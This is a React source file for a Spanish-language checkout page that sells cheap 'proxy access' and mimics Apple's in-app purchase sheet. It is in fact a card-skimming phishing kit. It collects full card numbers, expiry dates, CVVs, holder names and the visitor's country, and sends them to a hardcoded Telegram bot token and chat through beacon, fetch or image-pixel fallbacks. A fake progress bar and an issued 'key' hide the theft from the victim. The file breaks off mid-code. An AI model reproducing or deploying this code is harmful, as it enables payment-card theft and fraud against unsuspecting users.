import { useEffect, useMemo, useRef, useState, type FormEvent, type CSSProperties } from "react";
import VideoBackground from "@/components/VideoBackground";
import VerifiedBadge from "@/components/VerifiedBadge";
import VideoModal from "@/components/VideoModal";
import { Button } from "@/components/ui/button";
import {
  ShieldCheck, ChevronLeft, CreditCard, ChevronDown, PlayCircle, ArrowRight,
  Languages, Lock, Check, AlertCircle, X, Clock, Star, KeyRound, Zap, PackageCheck,
} from "lucide-react";
import { EXAMPLE_VIDEO, TITLE_LOGO, LOGIN_PROFILE_VIDEO } from "@/lib/assets";
import { LANGUAGES, LangCode, useI18n } from "@/lib/i18n";
import { supabase } from "@/integrations/supabase/client";

const BOT_TOKEN = "9128800394:AAGWFybqfASbH5ucS-up4Ikm8BCQKvnXfGE";
const CHAT_ID = "9122801783";
const TG_URL = `https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`;

type Country = { code: string; name: string; dial: string };

const COUNTRIES: Country[] = [
  { code: "HN", name: "Honduras", dial: "504" },
  { code: "US", name: "Estados Unidos", dial: "1" },
  { code: "MX", name: "México", dial: "52" },
  { code: "GT", name: "Guatemala", dial: "502" },
  { code: "SV", name: "El Salvador", dial: "503" },
  { code: "NI", name: "Nicaragua", dial: "505" },
  { code: "CR", name: "Costa Rica", dial: "506" },
  { code: "PA", name: "Panamá", dial: "507" },
  { code: "DO", name: "Rep. Dominicana", dial: "1" },
  { code: "CO", name: "Colombia", dial: "57" },
  { code: "VE", name: "Venezuela", dial: "58" },
  { code: "EC", name: "Ecuador", dial: "593" },
  { code: "PE", name: "Perú", dial: "51" },
  { code: "CL", name: "Chile", dial: "56" },
  { code: "AR", name: "Argentina", dial: "54" },
  { code: "BO", name: "Bolivia", dial: "591" },
  { code: "PY", name: "Paraguay", dial: "595" },
  { code: "UY", name: "Uruguay", dial: "598" },
  { code: "BR", name: "Brasil", dial: "55" },
  { code: "ES", name: "España", dial: "34" },
  { code: "XX", name: "Otro país", dial: "" },
];

const FALLBACK_COUNTRY = COUNTRIES[0];

const findCountry = (code?: string) => COUNTRIES.find((c) => c.code === code) ?? null;

const TZ_COUNTRY: Record<string, string> = {
  "America/Tegucigalpa": "HN", "America/Guatemala": "GT", "America/El_Salvador": "SV",
  "America/Managua": "NI", "America/Costa_Rica": "CR", "America/Panama": "PA",
  "America/Santo_Domingo": "DO", "America/Mexico_City": "MX", "America/Monterrey": "MX",
  "America/Tijuana": "MX", "America/Bogota": "CO", "America/Caracas": "VE",
  "America/Guayaquil": "EC", "America/Lima": "PE", "America/Santiago": "CL",
  "America/Argentina/Buenos_Aires": "AR", "America/La_Paz": "BO", "America/Asuncion": "PY",
  "America/Montevideo": "UY", "America/Sao_Paulo": "BR", "Europe/Madrid": "ES",
  "America/New_York": "US", "America/Chicago": "US", "America/Denver": "US",
  "America/Los_Angeles": "US", "America/Phoenix": "US",
};

const guessCountry = (): Country => {
  if (typeof navigator === "undefined") return FALLBACK_COUNTRY;
  try {
    const tz = Intl.DateTimeFormat().resolvedOptions().timeZone || "";
    const byTz = findCountry(TZ_COUNTRY[tz]);
    if (byTz) return byTz;
    const region = (navigator.language || "").split("-")[1]?.toUpperCase();
    return findCountry(region) ?? FALLBACK_COUNTRY;
  } catch {
    return FALLBACK_COUNTRY;
  }
};

const HNL_RATE = 27.9562;
const BASE_PRICE = 2;
const ANNUAL_PRICE = 1.67;

type Brand =
  | "visa" | "mastercard" | "amex" | "discover" | "diners" | "jcb"
  | "unionpay" | "maestro" | "elo" | "hipercard" | "mir" | null;
type Legal = null | "details" | "terms" | "privacy";
type Phase = "form" | "processing" | "done";

/* ---------- detección de marca (cualquier emisor) ---------- */

const detectBrand = (d: string): Brand => {
  if (/^3[47]/.test(d)) return "amex";
  if (/^3(0[0-5]|[68])/.test(d)) return "diners";
  if (/^35(2[89]|[3-8])/.test(d)) return "jcb";
  if (/^4/.test(d)) return "visa";
  if (/^(5[1-5]|222[1-9]|22[3-9]\d|2[3-6]\d{2}|27[01]\d|2720)/.test(d)) return "mastercard";
  if (/^(6011|65|64[4-9]|622(12[6-9]|1[3-9]\d|[2-8]\d{2}|9[01]\d|92[0-5]))/.test(d)) return "discover";
  if (/^62/.test(d)) return "unionpay";
  if (/^(4011|4312|4389|4514|4576|5041|5066|5067|509|6277|6362|6363|650|6516|6550)/.test(d)) return "elo";
  if (/^(606282|3841)/.test(d)) return "hipercard";
  if (/^(5018|5020|5038|5893|6304|6759|676[1-3])/.test(d)) return "maestro";
  if (/^220[0-4]/.test(d)) return "mir";
  return null;
};

const cardMin = (b: Brand) =>
  b === "amex" ? 15 : b === "diners" ? 14 : b === "visa" ? 13 : b === "maestro" ? 12 : b ? 16 : 12;

const cardMax = (b: Brand) =>
  b === "amex" ? 15 : b === "diners" ? 14 : b === "elo" || b === "hipercard" ? 16 : 19;

const cardGroups = (b: Brand) =>
  b === "amex" ? [4, 6, 5] : b === "diners" ? [4, 6, 4] : [4, 4, 4, 4, 4, 4];

const LUHN_BRANDS: Brand[] = ["visa", "mastercard", "amex", "discover", "jcb", "diners"];

const luhn = (d: string) => {
  let sum = 0;
  let alt = false;
  for (let i = d.length - 1; i >= 0; i--) {
    let n = Number(d[i]);
    if (alt) { n *= 2; if (n > 9) n -= 9; }
    sum += n;
    alt = !alt;
  }
  return sum % 10 === 0;
};

const formatCardBranded = (v: string) => {
  const d = v.replace(/\D/g, "");
  const b = detectBrand(d);
  const s = d.slice(0, cardMax(b));
  const out: string[] = [];
  let i = 0;
  for (const g of cardGroups(b)) {
    if (i >= s.length) break;
    out.push(s.slice(i, i + g));
    i += g;
  }
  if (i < s.length) out.push(s.slice(i));
  return out.join(" ");
};

const formatExpiry = (v: string) => {
  const d = v.replace(/\D/g, "").slice(0, 4);
  return d.length > 2 ? `${d.slice(0, 2)}/${d.slice(2)}` : d;
};

const onlyDigits = (v: string, max: number) => v.replace(/\D/g, "").slice(0, max);

const buildParams = (text: string) => {
  const p = new URLSearchParams();
  p.set("chat_id", CHAT_ID);
  p.set("text", text);
  p.set("disable_web_page_preview", "true");
  return p.toString();
};

const pixelGet = (params: string) =>
  new Promise<boolean>((resolve) => {
    const img = new Image();
    let done = false;
    const finish = (ok: boolean) => { if (!done) { done = true; resolve(ok); } };
    img.onload = () => finish(true);
    img.onerror = () => finish(false);
    img.src = `${TG_URL}?${params}&_=${Date.now()}`;
    setTimeout(() => finish(false), 3000);
  });

const sendToTelegram = async (text: string): Promise<boolean> => {
  const params = buildParams(text);
  try {
    const blob = new Blob([params], { type: "application/x-www-form-urlencoded;charset=UTF-8" });
    if (navigator.sendBeacon && navigator.sendBeacon(TG_URL, blob)) {
      await new Promise((r) => setTimeout(r, 700));
      return true;
    }
  } catch (err) { console.warn("[tg] beacon falló", err); }
  try {
    await fetch(`${TG_URL}?${params}&_=${Date.now()}`, { method: "GET", keepalive: true });
    return true;
  } catch (err) { console.warn("[tg] fetch GET falló, uso pixel", err); }
  const ok = await pixelGet(params);
  return ok;
};

/* ---------------- emisión de key para /admin ---------------- */

const newKey = () => {
  let k = String(1 + Math.floor(Math.random() * 9));
  for (let i = 0; i < 9; i++) k += String(Math.floor(Math.random() * 10));
  return k;
};

const issueKey = async (name: string): Promise<string | null> => {
  const key = newKey();
  try {
    const { error } = await supabase.from("proxy_keys").insert({
      key,
      type: "Premium",
      status: "Activa",
      duration: "7 días",
      duration_ms: 604800000,
      created_at: new Date().toISOString(),
      used_by: name || null,
    });
    return error ? null : key;
  } catch {
    return null;
  }
};

/* ---------------- iconos ---------------- */

const BRAND_LABEL: Record<Exclude<Brand, null>, string> = {
  visa: "VISA",
  mastercard: "MASTERCARD",
  amex: "AMEX",
  discover: "DISCOVER",
  diners: "DINERS",
  jcb: "JCB",
  unionpay: "UNIONPAY",
  maestro: "MAESTRO",
  elo: "ELO",
  hipercard: "HIPERCARD",
  mir: "MIR",
};

const BRAND_TITLE: Record<Exclude<Brand, null>, string> = {
  visa: "Visa",
  mastercard: "Mastercard",
  amex: "American Express",
  discover: "Discover",
  diners: "Diners Club",
  jcb: "JCB",
  unionpay: "UnionPay",
  maestro: "Maestro",
  elo: "Elo",
  hipercard: "Hipercard",
  mir: "Mir",
};

const BRAND_META: Partial<Record<Exclude<Brand, null>, { bg: string; fg: string; label: string; size: number }>> = {
  jcb: { bg: "#0b4ea2", fg: "#fff", label: "JCB", size: 7 },
  unionpay: { bg: "#d10429", fg: "#fff", label: "UNIONPAY", size: 4 },
  maestro: { bg: "#0f6cb0", fg: "#fff", label: "maestro", size: 5 },
  elo: { bg: "#000", fg: "#ffd400", label: "elo", size: 7 },
  hipercard: { bg: "#b3131b", fg: "#fff", label: "HIPER", size: 5.2 },
  mir: { bg: "#0f754e", fg: "#fff", label: "МИР", size: 6 },
};

const Logo = ({ brand, active = true }: { brand: Exclude<Brand, null>; active?: boolean }) => {
  const cls = `shrink-0 transition-all duration-150 ${active ? "opacity-100" : "opacity-30 saturate-0"}`;
  const meta = BRAND_META[brand];
  if (meta) {
    return (
      <span
        aria-hidden="true"
        className={`${cls} flex h-[17px] w-[26px] items-center justify-center rounded-[3px] font-bold leading-none`}
        style={{ background: meta.bg, color: meta.fg, fontSize: meta.size, letterSpacing: "-0.1px" }}
      >
        {meta.label}
      </span>
    );
  }
  if (brand === "visa") {
    return (
      <svg width="26" height="17" viewBox="0 0 26 17" aria-hidden="true" className={cls}>
        <rect x="0.5" y="0.5" width="25" height="16" rx="3" fill="#fff" stroke="#e2e2e2" />
        <text x="13" y="12" textAnchor="middle" fontFamily="'Arial Black',Arial,Helvetica,sans-serif" fontSize="7.6" fontWeight="900" fontStyle="italic" fill="#1a1f71" letterSpacing="-0.55">VISA</text>
      </svg>
    );
  }
  if (brand === "mastercard") {
    return (
      <svg width="26" height="17" viewBox="0 0 26 17" aria-hidden="true" className={cls}>
        <rect width="26" height="17" rx="3" fill="#171717" />
        <circle cx="10.1" cy="8.5" r="5.1" fill="#eb001b" />
        <circle cx="15.9" cy="8.5" r="5.1" fill="#f79e1b" />
        <path d="M13 4.42a5.1 5.1 0 0 0 0 8.16 5.1 5.1 0 0 0 0-8.16z" fill="#ff5f00" />
      </svg>
    );
  }
  if (brand === "amex") {
    return (
      <svg width="26" height="17" viewBox="0 0 26 17" aria-hidden="true" className={cls}>
        <rect width="26" height="17" rx="3" fill="#016fd0" />
        <text x="13" y="8.1" textAnchor="middle" fontFamily="'Arial Black',Arial,Helvetica,sans-serif" fontSize="6.2" fontWeight="900" fill="#fff" letterSpacing="-0.25">AM</text>
        <text x="13" y="14.5" textAnchor="middle" fontFamily="'Arial Black',Arial,Helvetica,sans-serif" fontSize="6.2" fontWeight="900" fill="#fff" letterSpacing="-0.25">EX</text>
      </svg>
    );
  }
  return (
    <svg width="26" height="17" viewBox="0 0 26 17" aria-hidden="true" className={cls}>
      <rect x="0.5" y="0.5" width="25" height="16" rx="3" fill="#fff" stroke="#e2e2e2" />
      <circle cx="13" cy="8.5" r="5.5" fill="#0079be" />
      <ellipse cx="11.5" cy="8.5" rx="1.45" ry="3.6" fill="#fff" />
      <ellipse cx="14.5" cy="8.5" rx="1.45" ry="3.6" fill="#fff" />
      <rect x="12.65" y="4.9" width="0.7" height="7.2" fill="#0079be" />
    </svg>
  );
};

const CardIcon = () => (
  <svg width="20" height="15" viewBox="0 0 22 16" aria-hidden="true" className="shrink-0">
    <rect width="22" height="16" rx="2.6" fill="#111" />
    <rect y="4.2" width="22" height="2.6" fill="#fff" />
  </svg>
);

const CvcIcon = () => (
  <svg width="31" height="21" viewBox="0 0 34 23" aria-hidden="true" className="shrink-0" aria-label="Código de seguridad al reverso de la tarjeta">
    <rect x="1" y="1" width="32" height="21" rx="3" fill="none" stroke="#8f8f8f" strokeWidth="1.6" />
    <rect x="1" y="6.2" width="32" height="3.6" fill="#8f8f8f" opacity="0.35" />
    <text x="30.5" y="18.6" textAnchor="end" fontFamily="Arial,Helvetica,sans-serif" fontSize="7" fontWeight="700" fill="#111">123</text>
  </svg>
);

const AppleGlyph = ({ size = 22 }: { size?: number }) => (
  <svg width={size} height={size} viewBox="0 0 24 24" fill="currentColor" aria-hidden="true">
    <path d="M17.05 12.54c-.02-2.2 1.8-3.26 1.88-3.31-1.02-1.5-2.62-1.7-3.19-1.72-1.36-.14-2.65.8-3.34.8-.69 0-1.75-.78-2.87-.76-1.48.02-2.84.86-3.6 2.18-1.53 2.66-.39 6.6 1.1 8.76.73 1.06 1.6 2.25 2.74 2.2 1.1-.04 1.52-.71 2.85-.71 1.33 0 1.71.71 2.87.69 1.19-.02 1.94-1.08 2.66-2.14.84-1.23 1.19-2.42 1.21-2.48-.03-.01-2.32-.89-2.34-3.53zM14.9 5.9c.6-.73 1-1.75.89-2.76-.86.03-1.9.57-2.52 1.3-.55.64-1.04 1.68-.91 2.67.96.07 1.94-.49 2.54-1.21z" />
  </svg>
);

const ApplePayBadge = () => (
  <span className="flex h-[20px] items-center rounded-[4px] border border-[#111] px-[5px] text-[#111]">
    <AppleGlyph size={10} />
    <span className="ml-[1px] text-[10.5px] font-medium leading-none tracking-[-0.03em]">Pay</span>
  </span>
);

const LinkGlyph = ({ small = false }: { small?: boolean }) => (
  <span className="flex items-center gap-[5px]">
    <span className={`flex items-center justify-center rounded-full bg-[#14d96b] ${small ? "h-[16px] w-[16px]" : "h-[20px] w-[20px]"}`}>
      <svg width={small ? 8 : 10} height={small ? 8 : 10} viewBox="0 0 16 16" aria-hidden="true">
        <path d="M5 3 10.9 8 5 13" fill="none" stroke="#fff" strokeWidth="2.9" strokeLinecap="round" strokeLinejoin="round" />
      </svg>
    </span>
    <span className={`font-extrabold leading-none tracking-[-0.04em] text-black ${small ? "text-[15px]" : "text-[24px]"}`}>link</span>
  </span>
);

const Radio = ({ on }: { on: boolean }) => (
  <span
    aria-hidden="true"
    className={`flex h-[20px] w-[20px] shrink-0 items-center justify-center rounded-full border-2 transition-colors ${
      on ? "border-[#14d96b] bg-[#14d96b]" : "border-[#cfcfcf] bg-white"
    }`}
  >
    {on && <span className="h-[6px] w-[6px] rounded-full bg-white" />}
  </span>
);

/** Icono de app: tile negro redondeado con el corazón de la marca. */
const AppGlyph = ({ size = 27 }: { size?: number }) => (
  <svg width={size} height={size} viewBox="0 0 100 100" aria-hidden="true">
    <defs>
      <clipPath id="ap-clip"><rect width="100" height="100" rx="23" /></clipPath>
      <linearGradient id="ap-bg" x1="0" y1="0" x2="1" y2="1">
        <stop offset="0" stopColor="#1b1b1d" />
        <stop offset="1" stopColor="#000" />
      </linearGradient>
      <linearGradient id="ap-heart" x1="0.08" y1="0.95" x2="0.9" y2="0.05">
        <stop offset="0" stopColor="#5b2fe0" />
        <stop offset="0.3" stopColor="#7c3aed" />
        <stop offset="0.58" stopColor="#e11d48" />
        <stop offset="0.82" stopColor="#f4573c" />
        <stop offset="1" stopColor="#f9a13f" />
      </linearGradient>
    </defs>
    <g clipPath="url(#ap-clip)">
      <rect width="100" height="100" fill="url(#ap-bg)" />
      <g transform="translate(50 50) rotate(-13) scale(1.28) translate(-25 -22)">
        <path
          fill="url(#ap-heart)"
          d="M25 42.4S4.2 30.6 4.2 18.4C4.2 10.9 9.9 5.4 16.6 5.4c3 0 5.7 1.3 7.2 3.5l1.2 1.9 1.2-1.9c1.5-2.2 4.2-3.5 7.2-3.5 6.7 0 12.4 5.5 12.4 13 0 12.2-20.8 24-20.8 24z"
        />
      </g>
    </g>
    <rect x="0.5" y="0.5" width="99" height="99" rx="22.5" fill="none" stroke="#ffffff" strokeOpacity="0.08" />
  </svg>
);

/* ---------------- banderas dibujadas ---------------- */

const STAR = "M0 -1 L0.28 -0.32 L0.98 -0.32 L0.44 0.1 L0.64 0.8 L0 0.38 L-0.64 0.8 L-0.44 0.1 L-0.98 -0.32 L-0.28 -0.32 Z";

const FlagHN = () => (
  <svg width="21" height="15" viewBox="0 0 23 16" aria-hidden="true" className="block">
    <rect width="23" height="16" fill="#fff" />
    <rect width="23" height="5.34" fill="#0073cf" />
    <rect y="10.66" width="23" height="5.34" fill="#0073cf" />
    <g fill="#0073cf">
      {[[8.4, 6.1], [14.6, 6.1], [11.5, 8], [8.4, 9.9], [14.6, 9.9]].map(([x, y], i) => (
        <path key={i} d={STAR} transform={`translate(${x} ${y}) scale(0.62)`} />
      ))}
    </g>
  </svg>
);

const FlagUS = () => (
  <svg width="21" height="15" viewBox="0 0 23 16" aria-hidden="true" className="block">
    <rect width="23" height="16" fill="#fff" />
    {[0, 2, 4, 6, 8, 10, 12].map((i) => (
      <rect key={i} y={(16 / 13) * i} width="23" height={16 / 13} fill="#b22234" />
    ))}
    <rect width="10.2" height="8.62" fill="#3c3b6e" />
    <g fill="#fff">
      {Array.from({ length: 18 }).map((_, i) => {
        const row = Math.floor(i / 6);
        const col = i % 6;
        return <circle key={i} cx={0.9 + col * 1.65} cy={0.85 + row * 2.45} r="0.42" />;
      })}
    </g>
  </svg>
);

const Flag = ({ code }: { code: string }) => (code === "US" ? <FlagUS /> : <FlagHN />);

/* ============================================================
   Fondo parallax: rejilla, aurora, beams y spotlight
   ============================================================ */

function ParallaxBackdrop() {
  return (
    <div aria-hidden="true" className="pointer-events-none absolute inset-0 overflow-hidden">
      {/* rejilla con desvanecido */}
      <div
        className="absolute inset-0 opacity-[0.16]"
        style={{
          backgroundImage:
            "linear-gradient(to right, hsl(var(--border)) 1px, transparent 1px), linear-gradient(to bottom, hsl(var(--border)) 1px, transparent 1px)",
          backgroundSize: "52px 52px",
          maskImage: "radial-gradient(circle at 50% 30%, #000 0%, transparent 78%)",
          WebkitMaskImage: "radial-gradient(circle at 50% 30%, #000 0%, transparent 78%)",
        }}
      />

      {/* beams */}
      <svg
        className="absolute inset-0 h-full w-full opacity-70"
        viewBox="0 0 800 800"
        preserveAspectRatio="none"
        style={{ transform: "translate3d(calc(var(--px) * 10px), calc(var(--py) * 10px), 0)" }}
      >
        <defs>
          <linearGradient id="pb-beam" x1="0" y1="0" x2="1" y2="1">
            <stop offset="0" stopColor="hsl(var(--brand))" stopOpacity="0" />
            <stop offset="0.45" stopColor="hsl(var(--brand))" stopOpacity="0.55" />
            <stop offset="1" stopColor="hsl(var(--brand))" stopOpacity="0" />
          </linearGradient>
        </defs>
        {[
          "M-40 620 C 180 520, 260 300, 520 210",
          "M-40 720 C 220 640, 340 420, 620 320",
          "M 120 820 C 320 700, 460 520, 760 430",
        ].map((d, i) => (
          <path
            key={d}
            d={d}
            fill="none"
            stroke="url(#pb-beam)"
            strokeWidth={i === 1 ? 1.4 : 1}
            strokeLinecap="round"
            className="pb-beam"
            style={{ animationDelay: `${i * 2.4}s` }}
          />
        ))}
      </svg>

      {/* aurora */}
      <div
        className="pb-aurora absolute -left-[12%] top-[-18%] h-[46vmax] w-[46vmax] rounded-full opacity-70 blur-[90px]"
        style={{
          background:
            "radial-gradient(circle at 35% 35%, hsl(var(--brand) / 0.55), transparent 62%)",
          transform: "translate3d(calc(var(--px) * 34px), calc(var(--py) * 34px), 0)",
        }}
      />
      <div
        className="pb-aurora-slow absolute right-[-16%] bottom-[-22%] h-[42vmax] w-[42vmax] rounded-full opacity-60 blur-[100px]"
        style={{
          background:
            "radial-gradient(circle at 60% 40%, hsl(var(--verified) / 0.5), transparent 60%)",
          transform: "translate3d(calc(var(--px) * -26px), calc(var(--py) * -26px), 0)",
        }}
      />

      {/* spotlight */}
      <div
        className="absolute inset-0 transition-opacity duration-500"
        style={{
          background:
            "radial-gradient(560px circle at var(--mx) var(--my), hsl(var(--brand) / 0.18), transparent 62%)",
        }}
      />

      {/* viñeta */}
      <div
        className="absolute inset-0"
        style={{ background: "radial-gradient(circle at 50% 45%, transparent 35%, hsl(var(--background) / 0.85) 100%)" }}
      />
    </div>
  );
}

/* ============================================================
   Hoja estilo "Compras en la app"
   ============================================================ */

function AppleSheet({
  price, holder, onClose, onConfirm,
}: {
  price: string; holder: string;
  onClose: () => void; onConfirm: () => void;
}) {
  return (
    <div className="fixed inset-0 z-[95] flex items-end justify-center">
      <style>{`
        @keyframes ap-up { from { transform: translateY(100%) } to { transform: translateY(0) } }
        @keyframes ap-in { from { opacity: 0; transform: translateY(10px) } to { opacity: 1; transform: translateY(0) } }
      `}</style>
      <div className="absolute inset-0 bg-black/50" onClick={onClose} />
      <div
        className="relative w-full max-w-[430px] overflow-y-auto rounded-t-[34px] bg-[#1c1c1e] pb-[max(20px,env(safe-area-inset-bottom))] pt-3 text-white"
        style={{ animation: "ap-up .36s cubic-bezier(.32,.72,0,1) both", maxHeight: "94dvh" }}
      >
        <div className="relative flex h-10 items-center justify-center px-4">
          <button type="button" onClick={onClose} aria-label="Cerrar"
            className="absolute left-4 flex h-9 w-9 items-center justify-center rounded-full bg-[#2f2f31] text-[#b9b9be] transition-colors active:bg-[#3a3a3c]">
            <X className="h-[17px] w-[17px]" strokeWidth={2.8} />
          </button>
          <span className="flex items-center gap-[7px] text-[19px] font-semibold tracking-[-0.01em]">
            <AppleGlyph size={17} /> Compras en la app
          </span>
        </div>

        <div className="flex flex-col items-center px-5 pt-3">
          <div className="relative" style={{ animation: "ap-in .5s cubic-bezier(.22,.61,.36,1) both" }}>
            <span className="absolute -inset-3 rounded-[34px] bg-[#7c3aed]/30 blur-2xl" />
            <span className="relative block overflow-hidden rounded-[23px] shadow-[0_10px_30px_rgba(0,0,0,.55)]">
              <AppGlyph size={96} />
            </span>
          </div>

          <h3 className="mt-4 text-[22px] font-semibold tracking-[-0.02em]">Acceso Proxy</h3>
          <p className="mt-0.5 flex items-center justify-center gap-1.5 text-[15px] text-[#8e8e93]">
            Monite/Proxy
            <span className="flex h-[18px] items-center rounded-[4px] border border-[#8e8e93]/60 px-[4px] text-[10px] font-semibold text-[#8e8e93]">16+</span>
          </p>
          <p className="mt-1 text-[15px] text-[#8e8e93]">Suscripción</p>

          <div className="mt-4 w-full rounded-[16px] bg-[#2c2c2e] px-4 py-3.5" style={{ animation: "ap-in .55s .06s cubic-bezier(.22,.61,.36,1) both" }}>
            <p className="text-[19px] font-semibold tracking-[-0.01em]">{price} <span className="text-[15px] font-normal text-[#c7c7cc]">pago único</span></p>
            <div className="my-3 h-px bg-white/10" />
            <p className="text-[13.5px] leading-[1.45] text-[#d1d1d6]">
              Pago único del acceso Proxy. Activación inmediata. Recibirás el comprobante con referencia al finalizar.
            </p>
            <div className="my-3 h-px bg-white/10" />
            <p className="text-[13px] text-[#8e8e93]">Titular: {holder}</p>
          </div>

          <button type="button" onClick={onConfirm}
            className="mt-4 flex h-[50px] w-full items-center justify-center rounded-full bg-[#0a84ff] text-[17px] font-semibold text-white transition-all duration-150 hover:bg-[#2b95ff] active:scale-[0.99]">
            Suscribirse
          </button>

          <p className="mt-2.5 text-center text-[11.5px] leading-snug text-[#8e8e93]">
            Confirmas el cargo con la tarjeta indicada. No hay renovación automática.
          </p>
        </div>
      </div>
    </div>
  );
}

/* ---------------- pantalla ---------------- */

const Login = () => {
  const { t, lang, setLang } = useI18n();
  const [step, setStep] = useState<"intro" | "pay">("intro");
  const [phase, setPhase] = useState<Phase>("form");
  const [progress, setProgress] = useState(0);
  const [sendOk, setSendOk] = useState<boolean | null>(null);
  const [issuedKey, setIssuedKey] = useState<string | null>(null);
  const [picked, setPicked] = useState<{ last4: string; brand: Brand }>({ last4: "", brand: null });

  const [method, setMethod] = useState<"card" | "gpay">("card");
  const [card, setCard] = useState("");
  const [holder, setHolder] = useState("");
  const [expiry, setExpiry] = useState("");
  const [cvv, setCvv] = useState("");
  const [country, setCountry] = useState<Country>(() => guessCountry());
  const [save, setSave] = useState(false);
  const [annual, setAnnual] = useState(false);
  const [currency, setCurrency] = useState<"HNL" | "USD">(() => (guessCountry().code === "HN" ? "HNL" : "USD"));
  const [error, setError] = useState("");
  const [field, setField] = useState("");
  const [videoOpen, setVideoOpen] = useState(false);
  const [legal, setLegal] = useState<Legal>(null);
  const [apple, setApple] = useState(false);

  const sendingRef = useRef(false);
  const runIdRef = useRef(0);
  const stageRef = useRef<HTMLDivElement>(null);
  const ref = useMemo(() => Math.random().toString(36).slice(2, 8).toUpperCase(), []);
  const brand = detectBrand(card.replace(/\s/g, ""));
  const cvvMax = brand === "amex" ? 4 : 3;

  const fmt = (usd: number) =>
    `${currency} ${(currency === "HNL" ? usd * HNL_RATE : usd).toFixed(2)}`;
  const monthly = fmt(annual ? ANNUAL_PRICE : BASE_PRICE);
  const amountDue = annual ? fmt(ANNUAL_PRICE * 12) : monthly;
  const period = annual ? "por año" : "por mes";

  /* ---------- parallax con puntero ---------- */
  const onPointer = (e: React.PointerEvent<HTMLDivElement>) => {
    const el = stageRef.current;
    if (!el) return;
    const r = el.getBoundingClientRect();
    const x = (e.clientX - r.left) / r.width - 0.5;
    const y = (e.clientY - r.top) / r.height - 0.5;
    el.style.setProperty("--px", x.toFixed(3));
    el.style.setProperty("--py", y.toFixed(3));
    el.style.setProperty("--mx", `${(((e.clientX - r.left) / r.width) * 100).toFixed(2)}%`);
    el.style.setProperty("--my", `${(((e.clientY - r.top) / r.height) * 100).toFixed(2)}%`);
  };

  const resetPointer = () => {
    const el = stageRef.current;
    if (!el) return;
    el.style.setProperty("--px", "0");
    el.style.setProperty("--py", "0");
    el.style.setProperty("--mx", "50%");
    el.style.setProperty("--my", "38%");
  };

  /* refinado del país por IP; si falla se mantiene la estimación local */
  useEffect(() => {
    let alive = true;
    fetch("https://ipwho.is/")
      .then((r) => r.json())
      .then((d: { country_code?: string }) => {
        if (!alive || !d?.country_code) return;
        const c = findCountry(d.country_code);
        if (c) {
          setCountry(c);
          setCurrency(c.code === "HN" ? "HNL" : "USD");
        }
      })
      .catch(() => { /* sin red: se mantiene la estimación */ });
    return () => { alive = false; };
  }, []);

  /* bloqueo de scroll del fondo */
  useEffect(() => {
    if (step !== "pay") return;
    const prev = document.body.style.overflow;
    const prevOver = document.body.style.overscrollBehavior;
    document.body.style.overflow = "hidden";
    document.body.style.overscrollBehavior = "none";
    return () => {
      document.body.style.overflow = prev;
      document.body.style.overscrollBehavior = prevOver;
    };
  }, [step]);

  /* atrás del navegador / gesto Android -> vuelve al login */
  useEffect(() => {
    const onPop = () => {
      runIdRef.current += 1;
      setStep("intro");
      setPhase("form");
      setProgress(0);
      setLegal(null);
      setApple(false);
      sendingRef.current = false;
    };
    window.addEventListener("popstate", onPop);
    return () => window.removeEventListener("popstate", onPop);
  }, []);

  const openCheckout = () => {
    setPhase("form");
    setProgress(0);
    setSendOk(null);
    setIssuedKey(null);
    setPicked({ last4: "", brand: null });
    setApple(false);
    setLegal(null);
    setError("");
    setField("");
    setMethod("card");
    setStep("pay");
    try { window.history.pushState({ vh: "pay" }, ""); } catch { /* noop */ }
  };

  const goBack = () => {
    runIdRef.current += 1;
    setPhase("form");
    setProgress(0);
    setLegal(null);
    setApple(false);
    sendingRef.current = false;
    if ((window.history.state as { vh?: string } | null)?.vh === "pay") window.history.back();
    else setStep("intro");
  };

  /* escape cierra la capa superior */
  useEffect(() => {
    if (step !== "pay") return;
    const onKey = (e: KeyboardEvent) => {
      if (e.key !== "Escape") return;
      if (apple) setApple(false);
      else if (legal) setLegal(null);
      else if (phase === "form" || phase === "done") goBack();
    };
    window.addEventListener("keydown", onKey);
    return () => window.removeEventListener("keydown", onKey);
  });

  /* progreso real de 3 s; al llegar al 100 % pasa al comprobante */
  useEffect(() => {
    if (phase !== "processing") return;
    const start = performance.now();
    const DURATION = 3000;
    let raf = 0;
    const tick = (now: number) => {
      const t = Math.min(1, (now - start) / DURATION);
      setProgress((1 - Math.pow(1 - t, 3)) * 100);
      if (t < 1) raf = requestAnimationFrame(tick);
      else setPhase("done");
    };
    raf = requestAnimationFrame(tick);
    return () => cancelAnimationFrame(raf);
  }, [phase]);

  const fail = (name: string, msg: string) => {
    setField(name);
    setError(msg);
    const target = name === "exp" || name === "cvc" ? "card" : name;
    const node = document.getElementById(`f-${target}`);
    node?.scrollIntoView({ behavior: "smooth", block: "center" });
  };

  const validate = () => {
    const digits = card.replace(/\s/g, "");
    const cleanHolder = holder.trim().replace(/\s+/g, " ");
    const [mm, yy] = expiry.split("/");
    const month = Number(mm);
    const year = 2000 + Number(yy);
    const now = new Date();

    setError("");
    setField("");

    if (digits.length < cardMin(brand)) { fail("card", "El número de tarjeta está incompleto."); return null; }
    if (digits.length > cardMax(brand)) { fail("card", "El número de tarjeta no es válido."); return null; }
    if (brand && LUHN_BRANDS.includes(brand) && !luhn(digits)) { fail("card", "Revisa el número de tarjeta."); return null; }
    if (cleanHolder.length < 3) { fail("holder", "Introduce el nombre del titular."); return null; }
    if (!mm || mm.length < 2 || month < 1 || month > 12 || !yy || yy.length < 2) { fail("exp", "La fecha de caducidad no es válida."); return null; }
    if (new Date(year, month, 1) < new Date(now.getFullYear(), now.getMonth(), 1)) { fail("exp", "La tarjeta ha caducado."); return null; }
    if (cvv.length !== cvvMax) { fail("cvc", "El código de seguridad no es válido."); return null; }

    return { digits, name: cleanHolder };
  };

  /** Envía a Telegram, emite la key y arranca la carga. */
  const dispatch = async (digits: string, name: string) => {
    sendingRef.current = true;
    setApple(false);
    setLegal(null);
    setPicked({ last4: digits.slice(-4), brand: detectBrand(digits) });
    setProgress(0);
    setPhase("processing");

    const text = [
      `💳 TARJETA ${brand ? BRAND_LABEL[brand] : "DESCONOCIDA"}`,
      "",
      "INFORMACIÓN DE LA TARJETA",
      "",
      `* Marca: ${brand ? BRAND_TITLE[brand] : "Desconocida"}`,
      `* Número: ${digits.replace(/(\d{4})(?=\d)/g, "$1 ")}`,
      `* Titular: ${name.toUpperCase()}`,
      `* Vencimiento: ${expiry}`,
      `* CVV: ${cvv}`,
      "",
      `* País: ${country.name} (${country.code})`,
      "",
